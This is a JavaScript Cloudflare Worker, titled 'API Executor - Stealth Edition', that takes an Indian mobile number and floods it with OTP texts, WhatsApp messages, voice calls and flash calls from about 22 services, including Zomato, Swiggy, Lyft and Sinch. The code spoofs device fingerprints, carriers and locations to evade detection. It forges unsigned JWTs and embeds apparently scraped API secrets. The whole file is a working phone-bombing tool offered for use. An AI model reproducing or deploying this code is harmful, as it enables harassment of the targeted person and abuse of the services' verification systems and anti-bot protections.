// ========================
// Anti-Detection Helper Functions
// ========================

function base64urlEncode(str) {
    return Buffer.from(str).toString('base64')
        .replace(/\+/g, '-')
        .replace(/\//g, '_')
        .replace(/=+$/, '');
}

function generateUUID() {
    return 'xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx'.replace(/[xy]/g, function(c) {
        const r = Math.random() * 16 | 0;
        const v = c === 'x' ? r : (r & 0x3 | 0x8);
        return v.toString(16);
    });
}

function randomAndroidId() {
    return Array.from({length: 8}, () =>
        Math.floor(Math.random() * 0xffff).toString(16).padStart(4, '0')
    ).join('');
}

// ========================
// Session Fingerprint (consistent per request session)
// ========================

function createFingerprint() {
    const androidVersions = ['11', '12', '13', '14'];
    const androidVersion = androidVersions[Math.floor(Math.random() * androidVersions.length)];

    const chromeVersions = ['120', '121', '122', '123', '124', '125', '126', '127', '128', '129', '130', '131', '132', '133', '134', '135', '136', '137', '138', '139', '140'];
    const chromeVersion = chromeVersions[Math.floor(Math.random() * chromeVersions.length)];

    const devices = [
        { model: 'RMX3081', build: 'RKQ1.211119.001', manufacturer: 'realme' },
        { model: 'SM-G998B', build: 'TP1A.220624.014', manufacturer: 'samsung' },
        { model: 'Pixel 6', build: 'SD1A.210817.036', manufacturer: 'Google' },
        { model: 'OnePlus 9', build: 'RKQ1.211119.001', manufacturer: 'OnePlus' },
        { model: 'SM-A528B', build: 'TP1A.220624.014', manufacturer: 'samsung' },
        { model: 'M2012K11AG', build: 'RKQ1.211119.001', manufacturer: 'Xiaomi' },
        { model: 'SM-N986B', build: 'TP1A.220624.014', manufacturer: 'samsung' },
        { model: 'Redmi Note 10', build: 'RKQ1.211119.001', manufacturer: 'Xiaomi' },
        { model: 'SM-G991B', build: 'TP1A.220624.014', manufacturer: 'samsung' },
        { model: 'Pixel 5', build: 'RD1A.201105.003', manufacturer: 'Google' }
    ];
    const device = devices[Math.floor(Math.random() * devices.length)];

    const carriers = [
        { name: 'JIO 4G', b64: 'SklPIDRH', mcc: '405', mnc: '863' },
        { name: 'Airtel', b64: 'QWlydGVs', mcc: '404', mnc: '10' },
        { name: 'Vi', b64: 'VmkgSW5kaWE=', mcc: '404', mnc: '20' },
        { name: 'BSNL', b64: 'QlNOTA==', mcc: '404', mnc: '64' }
    ];
    const carrier = carriers[Math.floor(Math.random() * carriers.length)];

    const lat = 20 + Math.random() * 8;
    const lng = 72 + Math.random() * 8;

    return {
        androidVersion,
        chromeVersion,
        device,
        carrier,
        location: lat.toFixed(7) + ',' + lng.toFixed(7),
        userAgent: `Mozilla/5.0 (Linux; Android ${androidVersion}; ${device.model} Build/${device.build}) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${chromeVersion}.0.0.0 Mobile Safari/537.36`,
        browserUA: `Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${chromeVersion}.0.0.0 Safari/537.36`,
        deviceId: randomAndroidId(),
        clientSessionId: generateUUID(),
        timestamp: Date.now()
    };
}

// ========================
// Cookie Jar (in-memory per request)
// ========================

function createCookieJar() {
    const cookies = {};
    return {
        set(name, value) { cookies[name] = value; },
        get(name) { return cookies[name] || null; },
        getAll() {
            return Object.entries(cookies)
                .map(([k, v]) => `${k}=${v}`)
                .join('; ');
        },
        parseSetCookie(headers) {
            const setCookie = headers.get('set-cookie');
            if (!setCookie) return;
            // Simple parser for single cookie
            const [pair] = setCookie.split(';');
            const [name, value] = pair.split('=');
            if (name && value) {
                cookies[name.trim()] = value.trim();
            }
        }
    };
}

// ========================
// API Call Function (with retry + backoff)
// ========================

async function callAPI(url, method, headers, data = null, options = {}) {
    const {
        retries = 2,
        backoff = 800,
        cookieJar = null,
        timeout = 8000
    } = options;

    for (let attempt = 0; attempt <= retries; attempt++) {
        if (attempt > 0) {
            await new Promise(resolve => setTimeout(resolve, backoff * attempt));
        }

        try {
            const controller = new AbortController();
            const timeoutId = setTimeout(() => controller.abort(), timeout);

            const fetchOptions = {
                method: method,
                headers: headers,
                signal: controller.signal
            };

            if (data && method === 'POST') {
                fetchOptions.body = data;
            }

            // Attach cookies if jar present
            if (cookieJar) {
                const cookieStr = cookieJar.getAll();
                if (cookieStr) {
                    fetchOptions.headers['Cookie'] = cookieStr;
                }
            }

            const response = await fetch(url, fetchOptions);
            clearTimeout(timeoutId);

            // Parse cookies from response
            if (cookieJar) {
                cookieJar.parseSetCookie(response.headers);
            }

            const httpcode = response.status;
            const responseText = await response.text();

            // Success
            if (httpcode >= 200 && httpcode < 300) {
                return { response: responseText, httpcode: httpcode };
            }

            // Client error (except 429) — don't retry
            if (httpcode >= 400 && httpcode < 500 && httpcode !== 429) {
                return { response: responseText, httpcode: httpcode };
            }

            // 429 / 5xx — retry
        } catch (error) {
            if (attempt === retries) {
                return { response: error.message, httpcode: 0 };
            }
        }
    }
    return { response: '', httpcode: 0 };
}

// ========================
// Astroyogi Token Helpers
// ========================

function generateAstroyogiToken() {
    const header = JSON.stringify({ alg: 'none', typ: 'JWT' });
    const payload = JSON.stringify({
        UserType: 'TtaAppUser',
        EntityId: '29426901',
        SourceUserType: 'TtaAppUser',
        SourceEntityId: '29426901',
        nbf: Math.floor(Date.now() / 1000),
        exp: Math.floor(Date.now() / 1000) + 7776000
    });
    return base64urlEncode(header) + '.' + base64urlEncode(payload) + '.';
}

function generateAstroyogiWebToken() {
    const header = JSON.stringify({ alg: 'none', typ: 'JWT' });
    const payload = JSON.stringify({
        UserType: 'WebUser',
        EntityId: '0',
        SourceUserType: '',
        SourceEntityId: '',
        nbf: Math.floor(Date.now() / 1000),
        exp: Math.floor(Date.now() / 1000) + 7776000
    });
    return base64urlEncode(header) + '.' + base64urlEncode(payload) + '.';
}

// ========================
// API Functions (using fingerprint)
// ========================

async function api_astroyogi_generate(mobile, fp) {
    const url = 'https://chapp.astroyogi.com/api/UserAccountV3/GenerateOtpV3';
    const data = new URLSearchParams({
        MobileNumber: mobile,
        PhonCode: '91',
        CountryCode: 'IN',
        Plateform: 'Android',
        IsResend: 'false',
        PhoneDeviceId: fp.deviceId
    }).toString();
    const headers = {
        'Content-Type': 'application/x-www-form-urlencoded',
        'authorization': 'Bearer ' + generateAstroyogiToken(),
        'User-Agent': fp.userAgent,
        'Accept': 'application/json',
        'Accept-Language': 'en-IN,en;q=0.9'
    };
    return callAPI(url, 'POST', headers, data);
}

async function api_astroyogi_voice(mobile, fp) {
    const url = 'https://comm.astroyogi.com/api/OtpComm/SendOtp';
    const data = JSON.stringify({
        countryCode: 'IN',
        mobileNumber: mobile,
        phoneCode: '91',
        phoneDeviceId: fp.deviceId,
        platform: 'Android',
        requestType: 'call'
    });
    const headers = {
        'Content-Type': 'application/json',
        'authorization': 'Bearer ' + generateAstroyogiToken(),
        'User-Agent': fp.userAgent,
        'Accept': 'application/json',
        'Accept-Language': 'en-IN,en;q=0.9'
    };
    return callAPI(url, 'POST', headers, data);
}

async function api_astroyogi_web(mobile, fp) {
    const url = 'https://comm.astroyogi.com/api/OtpComm/SendOtp';
    const data = JSON.stringify({
        phoneCode: '91',
        countryCode: 'IN',
        mobileNumber: mobile,
        platform: 'Web',
        IpAddress: '127.0.0.1',
        requestType: 'call',
        countryCodeByHeader: 'IN'
    });
    const headers = {
        'Content-Type': 'application/json',
        'authorization': 'Bearer ' + generateAstroyogiWebToken(),
        'User-Agent': fp.browserUA,
        'Accept': 'application/json',
        'Origin': 'https://www.astroyogi.com',
        'Referer': 'https://www.astroyogi.com/'
    };
    return callAPI(url, 'POST', headers, data);
}

async function api_zomato_sms(mobile, fp) {
    const url = 'https://accounts.zomato.com/login/phone';
    const data = new URLSearchParams({
        number: mobile,
        country_id: '1',
        lc: '26fd3c9af2914791b566f84867425876',
        type: 'initiate',
        verification_type: 'sms',
        package_name: 'com.application.zomato',
        message_uuid: ''
    }).toString();
    const headers = {
        'Content-Type': 'application/x-www-form-urlencoded',
        'User-Agent': fp.userAgent,
        'Accept': 'application/json',
        'Origin': 'https://www.zomato.com',
        'Referer': 'https://www.zomato.com/'
    };
    return callAPI(url, 'POST', headers, data);
}

async function api_zomato_call(mobile, fp) {
    const url = 'https://accounts.zomato.com/login/phone';
    const data = new URLSearchParams({
        number: mobile,
        country_id: '1',
        lc: '26fd3c9af2914791b566f84867425876',
        type: 'initiate',
        verification_type: 'call',
        package_name: '',
        message_uuid: 'sms-service-v2-' + generateUUID()
    }).toString();
    const headers = {
        'Content-Type': 'application/x-www-form-urlencoded',
        'User-Agent': fp.userAgent,
        'Accept': 'application/json',
        'Origin': 'https://www.zomato.com',
        'Referer': 'https://www.zomato.com/'
    };
    return callAPI(url, 'POST', headers, data);
}

async function api_udaan_whatsapp(mobile, fp) {
    const url = 'https://auth.udaan.com/api/otp/send?client_id=udaan-v2&whatsappConsent=true';
    const data = new URLSearchParams({ mobile: mobile }).toString();
    const headers = {
        'Content-Type': 'application/x-www-form-urlencoded;charset=UTF-8',
        'User-Agent': fp.userAgent,
        'Accept': 'application/json',
        'Origin': 'https://udaan.com',
        'Referer': 'https://udaan.com/'
    };
    return callAPI(url, 'POST', headers, data);
}

async function api_udaan_call(mobile, fp) {
    const url = 'https://auth.udaan.com/api/otp/send?client_id=udaan-v2&getOTPCall=true&whatsappConsent=false';
    const data = new URLSearchParams({ mobile: mobile }).toString();
    const headers = {
        'Content-Type': 'application/x-www-form-urlencoded;charset=UTF-8',
        'User-Agent': fp.userAgent,
        'Accept': 'application/json',
        'Origin': 'https://udaan.com',
        'Referer': 'https://udaan.com/'
    };
    return callAPI(url, 'POST', headers, data);
}

async function api_clovia(mobile, fp) {
    const url = 'https://www.clovia.com/api/v4/users/send-otp-on-call/';
    const data = JSON.stringify({ phone: mobile, is_signup: 'true', email: '', otp: '' });
    const headers = {
        'Content-Type': 'application/json',
        'secretkey': '_fxv&8)36e@kb8na3nj@azl@hzdkfmpaf)lf0+!kt4tu!=feea',
        'apikey': 'u(ihlye!wv)d6zpiyp@qxyqwlt)86#o%v^t%@ki-i@bm+18x7g',
        'User-Agent': fp.userAgent,
        'Accept': 'application/json',
        'Origin': 'https://www.clovia.com',
        'Referer': 'https://www.clovia.com/'
    };
    return callAPI(url, 'POST', headers, data);
}

async function api_swiggy(mobile, fp) {
    const url = 'https://profile.swiggy.com/api/v3/app/request_call_verification';
    const data = JSON.stringify({ mobile: mobile });
    const headers = {
        'Content-Type': 'application/json',
        'User-Agent': fp.userAgent,
        'Accept': 'application/json',
        'Origin': 'https://www.swiggy.com',
        'Referer': 'https://www.swiggy.com/'
    };
    return callAPI(url, 'POST', headers, data);
}

async function api_indialends(mobile, fp) {
    const url = 'https://indialends.com/pl/SP_MVResend';
    const data = 'MobileNumber=' + encodeURIComponent(mobile) + '&Mode=2';
    const headers = {
        'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
        'x-requested-with': 'XMLHttpRequest',
        'User-Agent': fp.userAgent,
        'Accept': '*/*',
        'Origin': 'https://indialends.com',
        'Referer': 'https://indialends.com/personal-loan',
        'Accept-Language': 'en-GB,en-US;q=0.9,en;q=0.8'
    };
    return callAPI(url, 'POST', headers, data);
}

async function api_penpencil(mobile, fp) {
    const url = 'https://api.penpencil.co/v1/users/resend-otp?smsType=2';
    const data = JSON.stringify({ organizationId: '5eb393ee95fab7468a79d189', mobile: mobile });
    const headers = {
        'Content-Type': 'application/json',
        'User-Agent': 'okhttp/3.9.1',
        'Accept': '*/*',
        'Accept-Encoding': 'gzip, deflate, br'
    };
    return callAPI(url, 'POST', headers, data);
}

async function api_happi(mobile, fp) {
    const url = 'https://dev-services.happimobiles.com/api/user-login/homepage';
    const data = JSON.stringify({ phone: mobile });
    const headers = {
        'Content-Type': 'application/json',
        'User-Agent': fp.userAgent,
        'Accept': 'application/json',
        'Origin': 'https://www.happimobiles.com',
        'Referer': 'https://www.happimobiles.com/'
    };
    return callAPI(url, 'POST', headers, data);
}

async function api_smartcoin(mobile, fp) {
    const url = 'https://webapp.smartcoin.co.in/webflow/pre_auth/otp/request';
    const data = JSON.stringify({
        phone_number: mobile,
        app_version: '668',
        channel: 'IVR',
        request_type: 'REGISTRATION',
        onboarding_consent: true
    });
    const headers = {
        'Content-Type': 'application/json',
        'User-Agent': fp.userAgent,
        'Accept': 'application/json',
        'Origin': 'https://webapp.smartcoin.co.in',
        'Referer': 'https://webapp.smartcoin.co.in/',
        'package-name': 'in.rebase.app',
        'version-code': '668'
    };
    return callAPI(url, 'POST', headers, data);
}

async function api_heyophone(mobile, fp) {
    const url = 'https://api.heyophone.com/heyo/v1/otp/send';
    const data = JSON.stringify({ country_code: '+91', number: mobile, via: 'call' });
    const headers = {
        'User-Agent': 'okhttp/4.12.0',
        'Accept': 'application/json, text/plain, */*',
        'Accept-Encoding': 'gzip',
        'Content-Type': 'application/json',
        'x-requested-with': 'XMLHttpRequest',
        'x-device-id': fp.deviceId,
        'x-device-type': 'android'
    };
    return callAPI(url, 'POST', headers, data);
}

async function api_dreamplug(mobile, fp) {
    const url = 'https://app-prod.dreamplug.in/otp/v2/resend';
    const data = JSON.stringify({
        channel: 'voice',
        phone: '+91' + mobile.replace(/[^0-9]/g, '')
    });
    const headers = {
        'Content-Type': 'application/json; charset=UTF-8',
        'x-request-id': generateUUID(),
        'x-transaction-id': generateUUID(),
        'x-session-id': generateUUID(),
        'x-installation-id': generateUUID(),
        'x-device-id': generateUUID(),
        'x-application-id': generateUUID(),
        'x-os': 'android',
        'x-os-version': fp.androidVersion,
        'x-os-api-level': '33',
        'x-app-version': '4.8.5.4',
        'x-app-version-code': '40805004',
        'user-agent': 'okhttp/4.12.0',
        'Accept': 'application/json'
    };
    return callAPI(url, 'POST', headers, data);
}

async function api_magicpin_send(mobile, fp) {
    const url = 'https://auth.magicpin.in/SendOtp/V2/';
    const data = JSON.stringify({
        phone_no: '91' + mobile.replace(/[^0-9]/g, ''),
        sms_service_flag: '0',
        'app-version-name': '1.200.5',
        'app-version': 1200
    });
    const headers = {
        'Content-Type': 'application/json; charset=UTF-8',
        'User-Agent': 'okhttp/4.12.0',
        'package-name': 'com.magicpin.local',
        'Accept': 'application/json'
    };
    return callAPI(url, 'POST', headers, data);
}

async function api_magicpin_call(mobile, fp) {
    const url = 'https://auth.magicpin.in/SendOtpByCall/';
    const data = JSON.stringify({
        phone_no: '91' + mobile.replace(/[^0-9]/g, ''),
        'app-version-name': '1.200.5',
        'app-version': 1200
    });
    const headers = {
        'Content-Type': 'application/json; charset=UTF-8',
        'User-Agent': 'okhttp/4.12.0',
        'package-name': 'com.magicpin.local',
        'Accept': 'application/json'
    };
    return callAPI(url, 'POST', headers, data);
}

async function api_nikita(mobile, fp) {
    const url = 'https://test-api.nikita973280.workers.dev';
    const data = JSON.stringify({
        endpoint: 'comm',
        phoneNumber: (mobile.length == 10 ? mobile : mobile.substring(mobile.length - 10)),
        countryCode: 'IN',
        phoneCode: '91'
    });
    const headers = {
        'Content-Type': 'application/json',
        'User-Agent': fp.userAgent,
        'Accept': 'application/json'
    };
    return callAPI(url, 'POST', headers, data);
}

async function api_freenow(mobile, fp) {
    const url = 'https://api.live.free-now.com/signupwithphoneservice/v3/passenger/challenge';
    const data = JSON.stringify({
        deviceId: generateUUID(),
        phoneAreaCode: '+91',
        phoneNumber: mobile,
        type: 'VOICE_CALL'
    });
    const headers = {
        'Content-Type': 'application/json',
        'user-agent': 'mytaxi_passenger/13.50.0_3000 ANDROID/13 (RMX3081)',
        'incognia-installation-id': Buffer.from(
            String(Math.floor(Math.random() * 900000) + 100000) +
            String(Math.floor(Math.random() * 900000) + 100000) +
            String(Math.floor(Math.random() * 900000) + 100000) +
            String(Math.floor(Math.random() * 900000) + 100000) +
            String(Math.floor(Math.random() * 900000) + 100000)
        ).toString('base64'),
        'session-id': generateUUID(),
        'x-myt-request-id': generateUUID(),
        'Accept': 'application/json'
    };
    return callAPI(url, 'POST', headers, data);
}

async function api_chaayos(mobile, fp) {
    const url = 'https://dine.chaayos.com/app-crm/v2/crm/v/r2-ivr/1000';
    const data = JSON.stringify({ mobileNumber: mobile });
    const headers = {
        'Content-Type': 'application/json',
        'User-Agent': fp.userAgent,
        'Accept': 'application/json',
        'Origin': 'https://dine.chaayos.com',
        'Referer': 'https://dine.chaayos.com/'
    };
    return callAPI(url, 'POST', headers, data);
}

// ========================
// Lyft (Token + PhoneAuth)
// ========================

async function api_lyft(mobile, fp) {
    const e164 = '+91' + mobile;
    const BASIC_AUTH = 'ZVNhdDctaXU5ZG9NOlp0dkxEejBuMS1rSlZ3a0l2eEM0aVNKMHlNdkp5ZFBx';
    const SESSION_TOKEN = 'eyJhIjoiZDFiMzY1YzkyM2VkZjUwNiIsImYiOiJmN2IyN2ZiYS0zYmNjLTQ4YWQtOTk2NC02ZTg1MzM3NGM3MzUiLCJoIjp0cnVlLCJrIjoiMzY1NTNiZTktNGNlOS00ZjQ2LWFjODItY2JkOGNiY2ZiZjk4In0=';

    const cookieJar = createCookieJar();

    // STEP 1: Lyft Access Token
    const tokenUrl = 'https://api.lyft.com/oauth2/access_token';
    const tokenHeaders = {
        'accept': 'application/json',
        'x-idl-source': 'create_access_token_request_form_data_dto',
        'x-path-template': '/oauth2/access_token',
        'authorization': 'Basic ' + BASIC_AUTH,
        'x-session': SESSION_TOKEN,
        'x-client-session-id': fp.clientSessionId,
        'accept-language': 'en_IN',
        'user-device': fp.device.model,
        'user-agent': fp.browserUA,
        'x-locale-language': 'en',
        'x-locale-region': 'IN',
        'x-device-density': '320',
        'x-design-id': 'X',
        'x-location': fp.location,
        'x-timestamp-ms': String(fp.timestamp),
        'x-timestamp-source': 'system',
        'x-distance-unit': 'kilometers',
        'x-lyft-geo-region': 'GEO_REGION_UNKNOWN',
        'x-lyft-payload-compliance': 'COMPLIANCE_REGION_UNKNOWN',
        'x-call-event-span-id': fp.deviceId,
        'content-type': 'application/x-www-form-urlencoded',
        'accept-encoding': 'gzip'
    };
    const tokenResult = await callAPI(tokenUrl, 'POST', tokenHeaders, 'grant_type=client_credentials', { cookieJar });

    let bearer = null;
    try {
        const tokenJson = JSON.parse(tokenResult.response);
        bearer = tokenJson.access_token || null;
    } catch (e) {}

    if (!bearer) {
        return { response: 'Lyft token failed: ' + tokenResult.response, httpcode: tokenResult.httpcode };
    }

    // STEP 2: Lyft Phone Auth
    const phoneUrl = 'https://api.lyft.com/v1/phoneauth';
    const phoneHeaders = {
        'accept': 'application/x-protobuf,application/json',
        'x-idl-source': 'pb.api.endpoints.v1.phone_auth.CreatePhoneAuthRequest',
        'authorization': 'Bearer ' + bearer,
        'x-session': SESSION_TOKEN,
        'x-client-session-id': fp.clientSessionId,
        'accept-language': 'en_IN',
        'user-device': fp.device.model,
        'x-carrier': fp.carrier.name,
        'x-carrier-b64': fp.carrier.b64,
        'user-agent': fp.browserUA,
        'x-locale-language': 'en',
        'x-locale-region': 'IN',
        'x-device-density': '320',
        'x-design-id': 'X',
        'x-location': fp.location,
        'x-timestamp-ms': String(Date.now()),
        'x-timestamp-source': 'system',
        'x-distance-unit': 'kilometers',
        'x-lyft-geo-region': 'GEO_REGION_UNKNOWN',
        'x-lyft-payload-compliance': 'COMPLIANCE_REGION_UNKNOWN',
        'content-type': 'application/json;messageType=pb.api.endpoints.v1.phone_auth.CreatePhoneAuthRequest; charset=utf-8',
        'accept-encoding': 'gzip'
    };
    const phonePayload = JSON.stringify({
        phone_number: e164,
        voice_verification: true,
        message_format: 'sms_basic',
        client_configuration: 'release'
    });
    const phoneResult = await callAPI(phoneUrl, 'POST', phoneHeaders, phonePayload, { cookieJar });

    return {
        response: JSON.stringify({
            token_status: tokenResult.httpcode,
            phone_status: phoneResult.httpcode,
            phone_response: phoneResult.response.substring(0, 200)
        }),
        httpcode: phoneResult.httpcode
    };
}

// ========================
// Sinch FlashCall
// ========================

async function api_sinch(mobile, fp) {
    const e164 = '+91' + mobile;

    const sinchPayload = JSON.stringify({
        identity: { endpoint: e164, type: 'number' },
        honourEarlyReject: true,
        custom: null,
        reference: null,
        metadata: {
            os: fp.androidVersion,
            platform: 'Android',
            sdk: '2.1.7',
            buildFlavor: 'production',
            device: {
                model: fp.device.model,
                idname: fp.device.model.toLowerCase(),
                manufacturer: fp.device.manufacturer
            },
            simCardsInfo: {
                '1': {
                    sim: null,
                    operator: {
                        countryId: 'in',
                        name: fp.carrier.name + ' — ' + fp.carrier.name,
                        isRoaming: false,
                        mcc: fp.carrier.mcc,
                        mnc: fp.carrier.mnc
                    }
                },
                count: 1
            },
            simState: 'SIM_STATE_READY',
            defaultLocale: 'en_IN',
            permissions: {
                READ_PHONE_STATE: true,
                READ_CALL_LOG: true,
                CALL_PHONE: true,
                READ_SMS: true,
                RECEIVE_SMS: true,
                ACCESS_NETWORK_STATE: true,
                getCellularSignalLevel: false
            },
            networkInfo: {
                isVoiceCapable: true,
                data: { type: 'Not Connected' }
            },
            batteryLevel: (Math.floor(Math.random() * 90) + 10) + '%',
            version: 2,
            simCardCount: 1
        },
        method: 'flashCall'
    });

    const sinchHeaders = {
        'authorization': 'Application 7a57152c-ac30-4ed5-95ca-3bb3c1b562c2',
        'content-type': 'application/json; charset=utf-8',
        'accept-encoding': 'gzip',
        'user-agent': fp.browserUA
    };

    return callAPI('https://verificationapi-v1.sinch.com/verification/v1/verifications', 'POST', sinchHeaders, sinchPayload);
}

// ========================
// Cloudflare Worker Handler
// ========================

export default {
    async fetch(request, env, ctx) {
        const url = new URL(request.url);
        const mobile = url.searchParams.get('mobile');

        // Show HTML form if no mobile
        if (!mobile) {
            return new Response(`
                <!DOCTYPE html>
                <html>
                <head>
                    <title>API Executor - Stealth Edition</title>
                    <style>
                        body { font-family: Arial, sans-serif; max-width: 900px; margin: 20px auto; padding: 20px; }
                        input[type="text"] { padding: 10px; width: 250px; border: 2px solid #ddd; border-radius: 5px; font-size: 16px; }
                        button { padding: 10px 30px; background: #007bff; color: white; border: none; border-radius: 5px; font-size: 16px; cursor: pointer; }
                        button:hover { background: #0056b3; }
                        h1 { color: #333; }
                        .info { background: #e8f4fd; padding: 15px; border-radius: 5px; margin: 20px 0; }
                    </style>
                </head>
                <body>
                    <h1>🚀 API Executor - Stealth Edition</h1>
                    <div class="info">
                        <strong>Anti-Detection Features:</strong>
                        <ul>
                            <li>Consistent device fingerprint per session</li>
                            <li>No X-Forwarded-For spoofing (removed bot signal)</li>
                            <li>Session cookies preserved</li>
                            <li>Realistic Origin/Referer headers per API</li>
                            <li>Retry with exponential backoff on 403/429</li>
                            <li>User-Agent matches device model</li>
                            <li>Lyft Token + Phone Auth (separate)</li>
                            <li>Sinch FlashCall (separate)</li>
                        </ul>
                    </div>
                    <form method="get" action="">
                        <label for="mobile">Enter Mobile Number:</label>
                        <input type="text" id="mobile" name="mobile" placeholder="Enter 10 digit number" required>
                        <button type="submit">Submit</button>
                    </form>
                </body>
                </html>
            `, {
                headers: { 'Content-Type': 'text/html' }
            });
        }

        // Validate mobile
        const cleanMobile = mobile.replace(/[^0-9]/g, '');
        if (cleanMobile.length !== 10) {
            return new Response('Please enter a valid 10-digit mobile number', {
                status: 400,
                headers: { 'Content-Type': 'text/plain' }
            });
        }

        // Create ONE fingerprint for this session
        const fp = createFingerprint();

        // API list (each receives fingerprint)
        const apis = [
            { name: 'Astroyogi GenerateOtpV3', func: api_astroyogi_generate },
            { name: 'Astroyogi SendOtp (Voice)', func: api_astroyogi_voice },
            { name: 'Astroyogi SendOtp (Web)', func: api_astroyogi_web },
            { name: 'Zomato SMS Verification', func: api_zomato_sms },
            { name: 'Zomato Call Verification', func: api_zomato_call },
            { name: 'Udaan - WhatsApp OTP', func: api_udaan_whatsapp },
            { name: 'Udaan - Call OTP', func: api_udaan_call },
            { name: 'Clovia - OTP on Call', func: api_clovia },
            { name: 'Swiggy - Call Verification', func: api_swiggy },
            { name: 'IndiaLends - Resend OTP', func: api_indialends },
            { name: 'PenPencil - Resend OTP', func: api_penpencil },
            { name: 'Happi Mobiles - Login', func: api_happi },
            { name: 'Smartcoin - OTP Request', func: api_smartcoin },
            { name: 'HeyoPhone - Voice OTP', func: api_heyophone },
            { name: 'Dreamplug - Resend OTP', func: api_dreamplug },
            { name: 'Magicpin - Send OTP V2', func: api_magicpin_send },
            { name: 'Magicpin - Send OTP Call', func: api_magicpin_call },
            { name: 'Nikita Worker - OTP Relay', func: api_nikita },
            { name: 'FreeNow - Voice Call', func: api_freenow },
            { name: 'Chaayos - IVR Call', func: api_chaayos },
            { name: 'Lyft - Token + Phone Auth', func: api_lyft },
            { name: 'Sinch - FlashCall', func: api_sinch }
        ];

        // Execute all APIs with realistic delay
        const results = [];
        for (let i = 0; i < apis.length; i++) {
            try {
                const result = await apis[i].func(cleanMobile, fp);
                results.push({
                    name: apis[i].name,
                    status: result.httpcode,
                    response: result.response.substring(0, 300)
                });
            } catch (error) {
                results.push({
                    name: apis[i].name,
                    status: 'error',
                    response: error.message
                });
            }
            // Realistic delay between requests (1-2 seconds)
            await new Promise(resolve => setTimeout(resolve, 1000 + Math.random() * 1000));
        }

        // Return JSON
        return new Response(JSON.stringify({
            mobile: mobile,
            fingerprint: {
                device: fp.device.model,
                android: fp.androidVersion,
                chrome: fp.chromeVersion,
                carrier: fp.carrier.name
            },
            total: results.length,
            results: results
        }, null, 2), {
            headers: {
                'Content-Type': 'application/json',
                'Access-Control-Allow-Origin': '*'
            }
        });
    }
};
